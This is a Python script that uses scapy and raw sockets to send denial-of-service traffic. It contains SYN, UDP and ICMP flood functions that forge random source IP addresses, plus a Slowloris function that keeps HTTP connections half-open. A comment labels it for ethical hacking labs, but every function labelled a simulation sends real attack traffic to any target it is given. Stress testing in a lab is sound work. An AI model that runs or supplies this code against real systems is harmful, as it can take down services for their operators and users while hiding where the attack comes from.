import random
import time
from scapy.all import IP, TCP, UDP, ICMP, send, RandShort

# WARNING: This script is for ethical hacking lab, testing, and educational use only!
# Do NOT run against unauthorized targets.

def simulate_syn_flood(target_ip, target_port, count=1000):
    """
    Simulates a TCP SYN flood by sending randomized source IP SYN packets.
    """
    print(f"[*] Starting SYN flood simulation to {target_ip}:{target_port} ({count} packets)")
    for i in range(count):
        # Generate random source IP
        src_ip = f"{random.randint(1, 254)}.{random.randint(1, 254)}.{random.randint(1, 254)}.{random.randint(1, 254)}"
        
        # Build scapy packet
        ip_layer = IP(src=src_ip, dst=target_ip)
        tcp_layer = TCP(sport=RandShort(), dport=target_port, flags="S")
        pkt = ip_layer / tcp_layer
        
        # Send packet without waiting for response
        send(pkt, verbose=0)
    print("[+] SYN flood simulation complete.")


def simulate_udp_flood(target_ip, target_port, count=1000):
    """
    Simulates a UDP flood by sending large volumetric randomized packets.
    """
    print(f"[*] Starting UDP flood simulation to {target_ip}:{target_port} ({count} packets)")
    for i in range(count):
        src_ip = f"{random.randint(1, 254)}.{random.randint(1, 254)}.{random.randint(1, 254)}.{random.randint(1, 254)}"
        
        ip_layer = IP(src=src_ip, dst=target_ip)
        udp_layer = UDP(sport=RandShort(), dport=target_port)
        
        # Add garbage payload to increase volume
        raw_payload = b"X" * 1024
        pkt = ip_layer / udp_layer / raw_payload
        
        send(pkt, verbose=0)
    print("[+] UDP flood simulation complete.")


def simulate_icmp_flood(target_ip, count=500):
    """
    Simulates an ICMP (Ping) flood.
    """
    print(f"[*] Starting ICMP flood simulation to {target_ip} ({count} packets)")
    for i in range(count):
        src_ip = f"{random.randint(1, 254)}.{random.randint(1, 254)}.{random.randint(1, 254)}.{random.randint(1, 254)}"
        
        ip_layer = IP(src=src_ip, dst=target_ip)
        icmp_layer = ICMP(type=8) # Echo Request
        
        pkt = ip_layer / icmp_layer
        send(pkt, verbose=0)
    print("[+] ICMP flood simulation complete.")


def simulate_slowloris(target_ip, target_port, connections=50):
    """
    Simulates the start of a Slowloris attack by opening connections
    and intentionally not finishing the requests.
    """
    import socket
    print(f"[*] Starting Slowloris simulation against {target_ip}:{target_port} with {connections} sockets")
    
    sockets = []
    try:
        # Open many sockets
        for _ in range(connections):
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(4)
            s.connect((target_ip, target_port))
            # Send partial HTTP request
            s.send("GET / HTTP/1.1\r\n".encode("utf-8"))
            s.send(f"Host: {target_ip}\r\n".encode("utf-8"))
            s.send("Accept-language: en-US,en,q=0.5\r\n".encode("utf-8"))
            sockets.append(s)
            
        print(f"[+] Successfully opened {len(sockets)} sockets. Keeping them alive...")
        
        # Keep them alive by sending a header very slowly
        for i in range(3): # Run for ~45 seconds
            time.sleep(15)
            print(f"[*] Sending keep-alive headers... (Tick {i+1})")
            for s in sockets:
                try:
                    s.send("X-a: b\r\n".encode("utf-8"))
                except socket.error:
                    pass
                    
    except Exception as e:
         print(f"[-] Slowloris simulation error (Server usually drops them): {e}")
    finally:
        for s in sockets:
            s.close()
        print("[+] Slowloris simulation complete.")